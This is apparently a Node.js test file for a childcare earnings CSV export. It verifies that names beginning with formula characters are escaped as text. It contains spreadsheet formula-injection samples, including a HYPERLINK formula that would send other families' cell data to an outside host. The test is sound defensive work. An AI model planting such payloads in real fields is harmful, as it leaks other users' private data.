import assert from "node:assert/strict";
import test from "node:test";
import { billsCsv, filterBills, shapeEarningsDesk } from "../src/lib/earnings-desk.ts";

/**
 * Centre earnings CSV. A parent sets the account name and the child name.
 * The desk reads those live names onto every bill, then the owner downloads
 * this file. A spreadsheet treats a cell that starts with = + - @ tab or
 * carriage return as a formula, so those cells must be text.
 */

const now = new Date(2026, 9, 15, 12, 0, 0);
const FORMULA_START = /^[=+\-@\t\r]/;

const otherFamily = {
  id: "other-family",
  status: "paid",
  grossCents: 9000,
  feeCents: 200,
  netCents: 8800,
  period: "2026-10",
  paidAt: "2026-10-02",
  dueAt: null,
  payoutOn: null,
  parentName: "Priya Shah",
  parentImage: null,
  childName: "Noah",
  number: "KE-4401",
  centreName: "North Elm",
  centrePhoto: null,
  listingId: "north",
  payoutRef: null,
  programStart: null,
  receiptUrl: null,
  items: [{ id: "line-other", description: "October care", cents: 9000 }],
};

function attackerBill(overrides) {
  return {
    id: "attacker",
    status: "paid",
    grossCents: 5000,
    feeCents: 100,
    netCents: 4900,
    period: "2026-10",
    paidAt: "2026-10-09",
    dueAt: null,
    payoutOn: null,
    parentName: "Alex Parent",
    parentImage: null,
    childName: "Rowan",
    number: "KE-10",
    centreName: "North Elm",
    centrePhoto: null,
    listingId: "north",
    payoutRef: null,
    programStart: null,
    receiptUrl: null,
    items: [{ id: "line-1", description: "October care", cents: 5000 }],
    ...overrides,
  };
}

function exportPaid(bills) {
  const desk = shapeEarningsDesk(
    {
      aggregates: [],
      bills,
      facts: null,
      payouts: "unknown",
      maskedEmail: null,
      truncated: false,
    },
    now,
  );
  return billsCsv(filterBills(desk.paid, { dates: "all", listingId: null, type: "all" }, now), "netCents");
}

function parseCsv(csv) {
  const rows = [];
  let row = [];
  let field = "";
  let quoted = false;
  let i = 0;
  while (i < csv.length) {
    const char = csv[i];
    if (quoted) {
      if (char === '"') {
        if (csv[i + 1] === '"') {
          field += '"';
          i += 2;
          continue;
        }
        quoted = false;
        i += 1;
        continue;
      }
      field += char;
      i += 1;
      continue;
    }
    if (char === '"') {
      quoted = true;
      i += 1;
      continue;
    }
    if (char === ",") {
      row.push(field);
      field = "";
      i += 1;
      continue;
    }
    if (char === "\n") {
      row.push(field);
      rows.push(row);
      row = [];
      field = "";
      i += 1;
      continue;
    }
    if (char === "\r" && csv[i + 1] === "\n") {
      row.push(field);
      rows.push(row);
      row = [];
      field = "";
      i += 2;
      continue;
    }
    field += char;
    i += 1;
  }
  if (field.length || row.length) {
    row.push(field);
    rows.push(row);
  }
  return rows.filter((record) => record.some((cell) => cell !== ""));
}

function textCell(original) {
  return FORMULA_START.test(original) ? `'${original}` : original;
}

test("earnings csv writes parent, child, and centre formulas as text", () => {
  const parent = '=HYPERLINK("http://a.co/"&D3&C3&G3,"x")';
  const child = "+D3&C3&G3";
  const centre = "@SUM(C2:C3)";
  assert.ok(parent.length <= 80);
  assert.ok(child.length <= 80);
  const csv = exportPaid([
    attackerBill({ parentName: `  ${parent}  `, childName: child, centreName: centre }),
    otherFamily,
  ]);
  const rows = parseCsv(csv);
  assert.deepEqual(rows[0], ["date", "status", "amount_cents", "parent", "child", "centre", "invoice"]);
  assert.equal(rows.length, 3);
  const attack = rows[1];
  const other = rows[2];
  assert.equal(attack.length, 7);
  assert.equal(other.length, 7);
  assert.equal(attack[2], "4900");
  assert.equal(attack[3], textCell(parent));
  assert.equal(attack[4], textCell(child));
  assert.equal(attack[5], textCell(centre));
  assert.equal(attack[6], "KE-10");
  assert.equal(FORMULA_START.test(attack[3]), false);
  assert.equal(FORMULA_START.test(attack[4]), false);
  assert.equal(FORMULA_START.test(attack[5]), false);
  assert.equal(other[2], "8800");
  assert.equal(other[3], "Priya Shah");
  assert.equal(other[4], "Noah");
  assert.equal(other[5], "North Elm");
  assert.equal(other[6], "KE-4401");
});

test("trimming a tab or carriage return still leaves a formula to neutralize", () => {
  const csv = exportPaid([
    attackerBill({ parentName: "\t=1+1", childName: "\r=2+2", centreName: "\t@SUM(C3)" }),
    otherFamily,
  ]);
  const attack = parseCsv(csv)[1];
  assert.equal(attack[3], "'=1+1");
  assert.equal(attack[4], "'=2+2");
  assert.equal(attack[5], "'@SUM(C3)");
  assert.equal(FORMULA_START.test(attack[3]), false);
  assert.equal(FORMULA_START.test(attack[4]), false);
  assert.equal(FORMULA_START.test(attack[5]), false);
});

test("a formula inside quotes, or one that starts a new line, is still text", () => {
  const parent = '=1+2";=1+2';
  const child = "=1\n+2";
  const centre = "-2+3";
  const csv = exportPaid([attackerBill({ parentName: parent, childName: child, centreName: centre })]);
  const rows = parseCsv(csv);
  assert.equal(rows.length, 2);
  const attack = rows[1];
  assert.equal(attack.length, 7);
  assert.equal(attack[3], textCell(parent));
  assert.equal(attack[4], textCell(child));
  assert.equal(attack[5], textCell(centre));
});

test("tab and carriage return stay on the cell when the desk did not trim them", () => {
  const parent = "\t=1+1";
  const child = "\r=2+2";
  const centre = "\t+3+3";
  const bill = {
    ...attackerBill({ parentName: parent, childName: child, centreName: centre }),
    status: "paid",
    lines: [],
    kinds: ["tuition"],
  };
  const csv = billsCsv([bill], "netCents");
  const attack = parseCsv(csv)[1];
  assert.equal(attack[3], textCell(parent));
  assert.equal(attack[4], textCell(child));
  assert.equal(attack[5], textCell(centre));
  assert.equal(attack[2], "4900");
});

test("ordinary names, including commas and apostrophes, stay as typed", () => {
  const csv = exportPaid([
    attackerBill({
      parentName: "Shah, Priya",
      childName: "Anne-Marie O'Brien",
      centreName: "Garderie de l'Érable",
    }),
  ]);
  const attack = parseCsv(csv)[1];
  assert.equal(attack[3], "Shah, Priya");
  assert.equal(attack[4], "Anne-Marie O'Brien");
  assert.equal(attack[5], "Garderie de l'Érable");
  assert.equal(attack[2], "4900");
  assert.equal(csv.includes("'Shah"), false);
});
